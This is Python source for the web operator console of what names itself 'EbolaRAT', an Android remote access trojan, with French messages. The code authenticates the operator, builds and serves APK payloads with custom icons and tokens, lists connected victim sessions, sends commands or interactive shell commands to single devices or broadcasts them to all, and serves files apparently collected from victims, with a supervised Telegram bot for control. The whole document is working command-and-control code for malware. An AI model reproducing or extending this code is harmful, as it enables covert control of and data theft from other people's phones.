    def __init__(self, addr, handler, console):
        self.console = console
        self.stop_event = threading.Event()
        super().__init__(addr, handler)

    def handle_error(self, request, client_address):
        exc = sys.exc_info()[1]
        if isinstance(exc, (BrokenPipeError, ConnectionResetError,
                            ConnectionAbortedError, TimeoutError)):
            return
        LOG.exception("Erreur requete console web")


# ===========================================================================
# Handler HTTP
# ===========================================================================
class _ConsoleHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "EbolaConsole/1.0"
    sys_version = ""

    @property
    def console(self):
        return self.server.console

    def log_message(self, fmt, *args):
        # Polling toutes les 2 s : ne pas inonder les logs du bot.
        return

    # --- helpers reponses ---------------------------------------------------
    def _security_headers(self):
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Permissions-Policy", "camera=(), microphone=(), geolocation=()")

    def _send_json(self, status, payload, close=False, extra_headers=None):
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        if close:
            self.close_connection = True
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Security-Policy", "default-src 'none'; frame-ancestors 'none'")
        self._security_headers()
        for key, value in (extra_headers or {}).items():
            self.send_header(key, value)
        if close:
            self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _send_error_json(self, status, message, close=False, extra_headers=None):
        self._send_json(status, {"ok": False, "error": message}, close=close,
                        extra_headers=extra_headers)

    def _send_bytes(self, status, body, content_type, csp=None):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        if csp:
            self.send_header("Content-Security-Policy", csp)
        self._security_headers()
        self.end_headers()
        self.wfile.write(body)

    # --- authentification Basic ---------------------------------------------
    def _authorized(self):
        header = self.headers.get("Authorization", "")
        if not header.startswith("Basic "):
            return False
        try:
            raw = base64.b64decode(header[6:].strip(), validate=True).decode("utf-8")
        except (binascii.Error, ValueError, UnicodeDecodeError):
            return False
        if ":" not in raw:
            return False
        user, password = raw.split(":", 1)
        ok_user = hmac.compare_digest(user.encode("utf-8"),
                                      self.console.user.encode("utf-8"))
        ok_pass = hmac.compare_digest(password.encode("utf-8"),
                                      self.console.password.encode("utf-8"))
        return ok_user and ok_pass

    def _require_auth(self):
        if self._authorized():
            return True
        self._send_json(
            401, {"ok": False, "error": "Authentification requise"}, close=True,
            extra_headers={
                "WWW-Authenticate": 'Basic realm="EbolaRAT Console", charset="UTF-8"',
            })
        return False

    def _mutation_guard(self):
        if self.headers.get(MUTATION_HEADER) != MUTATION_HEADER_VALUE:
            self._send_error_json(
                403, "En-tete X-Requested-With manquant", close=True)
            return False
        return True

    # --- GET ----------------------------------------------------------------
    def do_GET(self):
        parts = urlsplit(self.path)
        path = parts.path
        query = parse_qs(parts.query)
        if path.startswith("/api/control/"):
            self._handle_control_get(path, query)
            return
        if not self._require_auth():
            return
        try:
            if path in ("/", "/index.html"):
                self._serve_static("index.html", "text/html; charset=utf-8")
            elif path == "/app.css":
                self._serve_static("app.css", "text/css; charset=utf-8")
            elif path == "/app.js":
                self._serve_static("app.js", "text/javascript; charset=utf-8")
            elif path == "/api/state":
                self._send_json(200, self.console.build_state())
            elif path == "/api/events":
                try:
                    after = int((query.get("after") or ["0"])[0])
                except (TypeError, ValueError):
                    after = 0
                events, last_id = self.console.events.since(after)
                self._send_json(200, {"ok": True, "events": events, "last_id": last_id})
            elif path == "/api/files":
                self._send_json(200, {"ok": True, "files": self.console.list_files()})
            elif path == "/api/build/state":
                self._send_json(200, self.console.builds.state())
            elif path == "/api/bot/state":
                self._send_json(200, self.console.bot_state())
            elif path == "/api/tokens":
                self._send_json(200, {
                    "ok": True,
                    "tokens": self.console.tokens.list(),
                    "active_token": self.console.active_server_token(),
                })
            elif path.startswith("/api/build/icon/"):
                token = path[len("/api/build/icon/"):]
                icon = self.console.builds.resolve_icon(token)
                if icon is None:
                    self._send_error_json(404, "Icône introuvable")
                else:
                    icon_path, content_type = icon
                    with open(icon_path, "rb") as fh:
                        body = fh.read()
                    self._send_bytes(200, body, content_type,
                                     csp="default-src 'none'; sandbox")
            elif path.startswith("/builds/"):
                self._serve_build_artifact(unquote(path[len("/builds/"):]))
            elif path.startswith("/files/"):
                self._serve_file(path[len("/files/"):], query)
            else:
                self._send_error_json(404, "Route inconnue")
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            self.close_connection = True
        except Exception:
            LOG.exception("Erreur GET %s", path)
            try:
                self._send_error_json(500, "Erreur interne de la console")
            except Exception:
                self.close_connection = True

    def _serve_build_artifact(self, raw_name):
        file_path, name = self.console.builds.resolve_artifact(raw_name)
        if file_path is None:
            self._send_error_json(404, "APK introuvable")
            return
        try:
            size = os.path.getsize(file_path)
        except OSError:
            self._send_error_json(404, "APK introuvable")
            return
        self.send_response(200)
        self.send_header("Content-Type", "application/vnd.android.package-archive")
        self.send_header("Content-Length", str(size))
        self.send_header("Content-Disposition", _content_disposition("attachment", name))
        self.send_header("Cache-Control", "no-store")
        self._security_headers()
        self.end_headers()
        with open(file_path, "rb") as fh:
            while True:
                chunk = fh.read(65536)
                if not chunk:
                    break
                self.wfile.write(chunk)

    def _serve_static(self, name, content_type):
        root = os.path.realpath(self.console.static_dir)
        path = os.path.realpath(os.path.join(root, name))
        if os.path.dirname(path) != root or not os.path.isfile(path):
            self._send_error_json(404, "Fichier statique introuvable")
            return
        with open(path, "rb") as fh:
            body = fh.read()
        self._send_bytes(200, body, content_type, csp=APP_CSP)

    def _serve_file(self, raw_name, query):
        file_path, name = self.console.resolve_file(raw_name)
        if file_path is None:
            self._send_error_json(404, "Fichier introuvable")
            return
        try:
            size = os.path.getsize(file_path)
        except OSError:
            self._send_error_json(404, "Fichier introuvable")
            return
        ext = os.path.splitext(name)[1].lower()
        inline_type = INLINE_TYPES.get(ext)
        download = (query.get("download") or ["0"])[0].lower() in ("1", "true", "yes")
        if inline_type and not download:
            content_type = inline_type
            disposition = "inline"
        else:
            content_type = "application/octet-stream"
            disposition = "attachment"

        status = 200
        start, end = 0, size - 1
        range_header = self.headers.get("Range")
        if range_header and size > 0:
            match = re.match(r"^bytes=(\d*)-(\d*)$", range_header.strip())
            valid = match is not None and (match.group(1) or match.group(2))
            if valid:
                first, last = match.group(1), match.group(2)
                if first == "":
                    suffix = int(last)
                    if suffix <= 0:
                        valid = False
                    else:
                        start = max(0, size - suffix)
                        end = size - 1
                else:
                    start = int(first)
                    end = int(last) if last else size - 1
                    if start >= size or end < start:
                        valid = False
                    else:
                        end = min(end, size - 1)
            if not valid:
                self._send_error_json(
                    416, "Plage invalide",
                    extra_headers={"Content-Range": f"bytes */{size}"})
                return
            status = 206
        elif range_header and size == 0:
            self._send_error_json(
                416, "Plage invalide",
                extra_headers={"Content-Range": "bytes */0"})
            return

        length = max(0, end - start + 1) if status == 206 else size
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(length))
        self.send_header("Accept-Ranges", "bytes")
        if status == 206:
            self.send_header("Content-Range", f"bytes {start}-{end}/{size}")
        self.send_header("Content-Disposition", _content_disposition(disposition, name))
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Security-Policy", "default-src 'none'; sandbox")
        self._security_headers()
        self.end_headers()
        if length <= 0:
            return
        remaining = length
        with open(file_path, "rb") as fh:
            fh.seek(start)
            while remaining > 0:
                chunk = fh.read(min(65536, remaining))
                if not chunk:
                    break
                self.wfile.write(chunk)
                remaining -= len(chunk)

    # --- POST ---------------------------------------------------------------
    def do_POST(self):
        path = urlsplit(self.path).path
        if path.startswith("/api/control/"):
            self._handle_control_post(path)
            return
        if not self._require_auth():
            return
        try:
            if not self._mutation_guard():
                return
            if path == "/api/build/icon":
                self._handle_icon_upload()
                return
            ctype = (self.headers.get("Content-Type") or "").split(";", 1)[0].strip().lower()
            if ctype != "application/json":
                self._send_error_json(415, "Content-Type application/json requis", close=True)
                return
            length_raw = self.headers.get("Content-Length")
            try:
                length = int(length_raw) if length_raw is not None else 0
            except ValueError:
                length = -1
            if length < 0:
                self._send_error_json(400, "Content-Length invalide", close=True)
                return
            if length > MAX_BODY_BYTES:
                self._send_error_json(413, "Corps de requete trop volumineux", close=True)
                return
            raw = self.rfile.read(length) if length else b""
            try:
                data = json.loads(raw.decode("utf-8")) if raw else {}
            except (ValueError, UnicodeDecodeError):
                self._send_error_json(400, "JSON invalide")
                return
            if not isinstance(data, dict):
                self._send_error_json(400, "Objet JSON attendu")
                return
            self._route_post(path, data)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            self.close_connection = True
        except Exception:
            LOG.exception("Erreur POST %s", path)
            try:
                self._send_error_json(500, "Erreur interne de la console")
            except Exception:
                self.close_connection = True

    def _handle_icon_upload(self):
        ctype = (self.headers.get("Content-Type") or "").split(";", 1)[0].strip().lower()
        ext = {"image/png": ".png", "image/jpeg": ".jpg", "image/jpg": ".jpg"}.get(ctype)
        if not ext:
            self._send_error_json(415, "Image PNG ou JPG requise", close=True)
            return
        length_raw = self.headers.get("Content-Length")
        try:
            length = int(length_raw) if length_raw is not None else -1
        except ValueError:
            length = -1
        if length <= 0:
            self._send_error_json(400, "Fichier image vide", close=True)
            return
        if length > MAX_ICON_BYTES:
            self._send_error_json(413, "Image trop volumineuse (8 Mo maximum)", close=True)
            return
        data = self.rfile.read(length)
        ok, result = self.console.builds.save_icon(data, ext)
        if not ok:
            self._send_error_json(400, str(result))
            return
        payload = {"ok": True}
        payload.update(result)
        self._send_json(200, payload)

    # --- API interne de controle (bot Telegram supervise) -------------------
    def _internal_authorized(self):
        expected = self.console.control_token or ""
        provided = self.headers.get("X-Control-Token", "")
        if not expected or not provided:
            return False
        return hmac.compare_digest(provided.encode("utf-8"), expected.encode("utf-8"))

    def _handle_control_get(self, path, query):
        try:
            if not self._internal_authorized():
                self._send_error_json(403, "Jeton de controle invalide.", close=True)
                return
            control = self.console.control
            if path == "/api/control/status":
                self._send_json(200, {"ok": True, "status": control.status()})
                return
            if path == "/api/control/sessions":
                self._send_json(200, {"ok": True, "sessions": self.console.control_sessions()})
                return
            if path == "/api/control/active":
                self._send_json(200, {"ok": True, "session": self.console.control_active()})
                return
            if path == "/api/control/events":
                raw_after = (query.get("after") or ["-1"])[0]
                try:
                    after = int(raw_after)
                except (TypeError, ValueError):
                    after = -1
                events, last_id = self.console.control_events(after)
                self._send_json(200, {"ok": True, "events": events, "last_id": last_id})
                return
            self._send_error_json(404, "Route de controle inconnue")
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            self.close_connection = True
        except Exception:
            LOG.exception("Erreur controle GET %s", path)
            try:
                self._send_error_json(500, "Erreur interne de la console")
            except Exception:
                self.close_connection = True

    def _handle_control_post(self, path):
        try:
            if not self._internal_authorized():
                self._send_error_json(403, "Jeton de controle invalide.", close=True)
                return
            ctype = (self.headers.get("Content-Type") or "").split(";", 1)[0].strip().lower()
            if ctype != "application/json":
                self._send_error_json(415, "Content-Type application/json requis", close=True)
                return
            length_raw = self.headers.get("Content-Length")
            try:
                length = int(length_raw) if length_raw is not None else 0
            except ValueError:
                length = -1
            if length < 0:
                self._send_error_json(400, "Content-Length invalide", close=True)
                return
            if length > MAX_BODY_BYTES:
                self._send_error_json(413, "Corps de requete trop volumineux", close=True)
                return
            raw = self.rfile.read(length) if length else b""
            try:
                data = json.loads(raw.decode("utf-8")) if raw else {}
            except (ValueError, UnicodeDecodeError):
                self._send_error_json(400, "JSON invalide")
                return
            if not isinstance(data, dict):
                self._send_error_json(400, "Objet JSON attendu")
                return
            self._route_control_post(path, data)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            self.close_connection = True
        except Exception:
            LOG.exception("Erreur controle POST %s", path)
            try:
                self._send_error_json(500, "Erreur interne de la console")
            except Exception:
                self.close_connection = True

    @staticmethod
    def _control_ref(data):
        ref = data.get("ref")
        if ref is not None and not isinstance(ref, str):
            raise ValueError("Reference invalide.")
        return ref

    def _route_control_post(self, path, data):
        control = self.console.control
        if path in ("/api/control/start", "/api/control/stop", "/api/control/restart"):
            action = path.rsplit("/", 1)[-1]
            if action == "start":
                ok, msg = control.start()
            elif action == "stop":
                ok, msg = control.stop()
            else:
                ok, msg = control.restart()
            self._send_json(200, {"ok": bool(ok), "message": str(msg),
                                  "error": "" if ok else str(msg)})
            return
        if path == "/api/control/select":
            try:
                ref = self._control_ref(data)
            except ValueError as exc:
                self._send_error_json(400, str(exc))
                return
            ok, res = control.select(ref)
            if ok:
                self._send_json(200, {
                    "ok": True,
                    "session": self.console.control_session_dict(res, is_active=True)})
            else:
                self._send_json(200, {"ok": False, "error": str(res)})
            return
        if path == "/api/control/resolve":
            try:
                ref = self._control_ref(data)
            except ValueError as exc:
                self._send_error_json(400, str(exc))
                return
            session, err = control.resolve(ref)
            if session is not None:
                self._send_json(200, {
                    "ok": True,
                    "session": self.console.control_session_dict(session)})
            else:
                self._send_json(200, {"ok": False,
                                      "error": str(err or "Client introuvable")})
            return
        if path == "/api/control/send":
            command = data.get("command")
            if not isinstance(command, str) or not command.strip():
                self._send_error_json(400, "Commande vide")
                return
            command = command.strip()
            if len(command) > MAX_COMMAND_CHARS:
                self._send_error_json(400, "Commande trop longue")
                return
            try:
                ref = self._control_ref(data)
            except ValueError as exc:
                self._send_error_json(400, str(exc))
                return
            ok, res = control.send(command, ref=ref)
            if not ok:
                self._send_json(200, {"ok": False, "error": str(res)})
                return
            if isinstance(res, str):
                self._send_json(200, {"ok": True, "queued": True,
                                      "message": str(res), "session": None})
            else:
                self._send_json(200, {
                    "ok": True, "queued": False,
                    "message": f"Commande envoyée à {control.describe(res)}",
                    "session": self.console.control_session_dict(res, is_active=True),
                })
            return
        if path == "/api/control/broadcast":
            command = data.get("command")
            if not isinstance(command, str) or not command.strip():
                self._send_error_json(400, "Commande vide")
                return
            command = command.strip()
            if len(command) > MAX_COMMAND_CHARS:
                self._send_error_json(400, "Commande trop longue")
                return
            if not control.running:
                self._send_json(200, {"ok": False, "error": "Serveur arrete."})
                return
            sent, total, msg = control.broadcast(command)
            self._send_json(200, {"ok": True, "sent": int(sent), "total": int(total),
                                  "message": str(msg)})
            return
        if path == "/api/control/label":
            label = data.get("label")
            if not isinstance(label, str):
                self._send_error_json(400, "Label invalide")
                return
            ok, res = control.label(data.get("ref"), label)
            self._send_json(200, {"ok": bool(ok), "message": str(res),
                                  "error": "" if ok else str(res)})
            return
        if path == "/api/control/unlabel":
            label = data.get("label")
            if not isinstance(label, str):
                self._send_error_json(400, "Label invalide")
                return
            ok, res = control.unlabel(label)
            self._send_json(200, {"ok": bool(ok), "message": str(res),
                                  "error": "" if ok else str(res)})
            return
        if path == "/api/control/disconnect":
            try:
                ref = self._control_ref(data)
            except ValueError as exc:
                self._send_error_json(400, str(exc))
                return
            ok, res = control.disconnect(ref)
            self._send_json(200, {"ok": bool(ok), "message": str(res),
                                  "error": "" if ok else str(res)})
            return
        if path == "/api/control/logs":
            ok, res = control.logs(data.get("ref"))
            if ok:
                self._send_json(200, {"ok": True, "text": str(res)})
            else:
                self._send_json(200, {"ok": False, "error": str(res)})
            return
        self._send_error_json(404, "Route de controle inconnue")

    def _route_post(self, path, data):
        control = self.console.control

        if path in ("/api/bot/start", "/api/bot/stop", "/api/bot/restart"):
            supervisor = self.console.bot_supervisor
            if supervisor is None:
                self._send_error_json(
                    400, "Pilotage du bot indisponible en mode intégré "
                         "(lancez ebolarat_web.py).")
                return
            action = path.rsplit("/", 1)[-1]
            try:
                if action == "start":
                    ok, msg = supervisor.start()
                elif action == "stop":
                    ok, msg = supervisor.stop()
                else:
                    ok, msg = supervisor.restart()
            except Exception as exc:
                LOG.exception("Action bot Telegram %s", action)
                ok, msg = False, f"Erreur superviseur : {exc}"
            if ok:
                self._send_json(200, {"ok": True, "message": str(msg)})
            else:
                code = 409 if "déjà" in str(msg) else 400
                self._send_json(code, {"ok": False, "error": str(msg)})
            return

        if path == "/api/tokens/generate":
            try:
                entry = self.console.tokens.generate()
                self.console.apply_server_token(entry["token"])
            except Exception as exc:
                LOG.exception("Generation de token impossible")
                self._send_error_json(500, f"Génération du token impossible : {exc}")
                return
            self._send_json(200, {
                "ok": True, "token": entry,
                "active_token": self.console.active_server_token(),
                "message": "Token généré et appliqué au serveur (.env mis à jour).",
            })
            return

        if path == "/api/tokens/activate":
            try:
                token_value = _validate_shared_token(data.get("token"))
            except ValueError as exc:
                self._send_error_json(400, str(exc))
                return
            if not token_value:
                self._send_error_json(
                    400, "Token vide : utilisez l'action de désactivation.")
                return
            try:
                entry = self.console.tokens.remember(token_value)
                self.console.apply_server_token(token_value)
            except Exception as exc:
                LOG.exception("Activation de token impossible")
                self._send_error_json(500, f"Activation du token impossible : {exc}")
                return
            self._send_json(200, {
                "ok": True, "token": entry,
                "active_token": self.console.active_server_token(),
                "message": "Token actif du serveur mis à jour (.env).",
            })
            return

        if path == "/api/tokens/clear":
            try:
                self.console.apply_server_token("")
            except Exception as exc:
                LOG.exception("Desactivation du token impossible")
                self._send_error_json(500, f"Désactivation du token impossible : {exc}")
                return
            self._send_json(200, {
                "ok": True, "active_token": "",
                "message": "Token retiré du serveur (.env mis à jour).",
            })
            return

        if path == "/api/build/start":
            ok, payload, code = self.console.builds.start_build(data)
            if ok:
                raw_token = data.get("token")
                if isinstance(raw_token, str) and raw_token.strip():
                    try:
                        token_clean = raw_token.strip()
                        job = payload.get("job") or {}
                        apk_name = (job.get("params") or {}).get("apk_name", "")
                        self.console.tokens.record_use(token_clean, apk_name=apk_name)
                        self.console.apply_server_token(token_clean)
                    except Exception:
                        LOG.exception("Synchronisation du token serveur impossible")
            self._send_json(code, payload)
            return

        if path in ("/api/server/start", "/api/server/stop", "/api/server/restart"):
            action = path.rsplit("/", 1)[-1]
            if action == "start":
                ok, msg = control.start()
            elif action == "stop":
                ok, msg = control.stop()
            else:
                ok, msg = control.restart()
            if ok:
                self._send_json(200, {"ok": True, "message": str(msg)})
            else:
                self._send_json(200, {"ok": False, "error": str(msg)})
            return

        if path == "/api/broadcast":
            command = data.get("command")
            if not isinstance(command, str) or not command.strip():
                self._send_error_json(400, "Commande vide")
                return
            command = command.strip()
            if len(command) > MAX_COMMAND_CHARS:
                self._send_error_json(400, "Commande trop longue")
                return
            if not control.running:
                self._send_json(200, {"ok": False, "error": "Serveur arrêté."})
                return
            sent, total, msg = control.broadcast(command)
            self.console.log_broadcast(command, sent, total, msg)
            self._send_json(200, {"ok": True, "message": str(msg),
                                  "sent": sent, "total": total})
            return

        match = re.match(r"^/api/sessions/([^/]+)/(select|label|disconnect|command)$", path)
        if match:
            sid = unquote(match.group(1))
            action = match.group(2)
            if action == "select":
                ok, res = control.select(sid)
                if ok:
                    self._send_json(200, {
                        "ok": True,
                        "message": f"Client sélectionné : {control.describe(res)}"})
                else:
                    self._send_json(200, {"ok": False, "error": str(res)})
                return
            if action == "label":
                label = data.get("label")
                if not isinstance(label, str):
                    self._send_error_json(400, "Label invalide")
                    return
                ok, res = control.label(sid, label)
                if ok:
                    self._send_json(200, {"ok": True, "message": str(res)})
                else:
                    self._send_json(200, {"ok": False, "error": str(res)})
                return
            if action == "disconnect":
                ok, res = control.disconnect(sid)
                if ok:
                    self._send_json(200, {"ok": True, "message": str(res)})
                else:
                    self._send_json(200, {"ok": False, "error": str(res)})
                return
            # action == "command"
            command = data.get("command")
            if not isinstance(command, str) or not command.strip():
                self._send_error_json(400, "Commande vide")
                return
            command = command.strip()
            if len(command) > MAX_COMMAND_CHARS:
                self._send_error_json(400, "Commande trop longue")
                return
            session, _err = control.resolve(sid)
            ok, res = control.send(command, ref=sid)
            if not ok:
                self._send_json(200, {"ok": False, "error": str(res)})
                return
            queued = isinstance(res, str)
            message = str(res) if queued else f"Commande envoyée à {control.describe(res)}"
            target = session if session is not None else (None if queued else res)
            info = _format_session(target) if target is not None else None
            shell_line = False
            if info is not None:
                low = command.lower()
                client_id = info.get("client_id")
                shell_before = self.console._is_shell(client_id)
                if not queued:
                    if low == "shell":
                        self.console._mark_shell(client_id, True)
                    elif low in ("exit", "bye"):
                        self.console._mark_shell(client_id, False)
                shell_line = shell_before and low != "shell"
            self.console.log_command(command, info, queued=queued,
                                     message=message, shell=shell_line)
            self._send_json(200, {"ok": True, "message": message, "queued": queued})
            return

        self._send_error_json(404, "Route inconnue")

    # --- DELETE -------------------------------------------------------------
    def do_DELETE(self):
        if not self._require_auth():
            return
        path = urlsplit(self.path).path
        try:
            if not self._mutation_guard():
                return
            match = re.match(r"^/api/tokens/([a-f0-9]{6,32})$", path)
            if match:
                if self.console.tokens.delete(match.group(1)):
                    self._send_json(200, {"ok": True,
                                          "message": "Token supprimé de l'historique."})
                else:
                    self._send_json(404, {"ok": False, "error": "Token introuvable."})
                return
            match = re.match(r"^/api/labels/(.+)$", path)
            if match:
                label = unquote(match.group(1))
                ok, res = self.console.control.unlabel(label)
                if ok:
                    self._send_json(200, {"ok": True, "message": str(res)})
                else:
                    self._send_json(200, {"ok": False, "error": str(res)})
                return
            self._send_error_json(404, "Route inconnue")
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            self.close_connection = True
        except Exception:
            LOG.exception("Erreur DELETE %s", path)
            try:
                self._send_error_json(500, "Erreur interne de la console")
            except Exception:
                self.close_connection = True
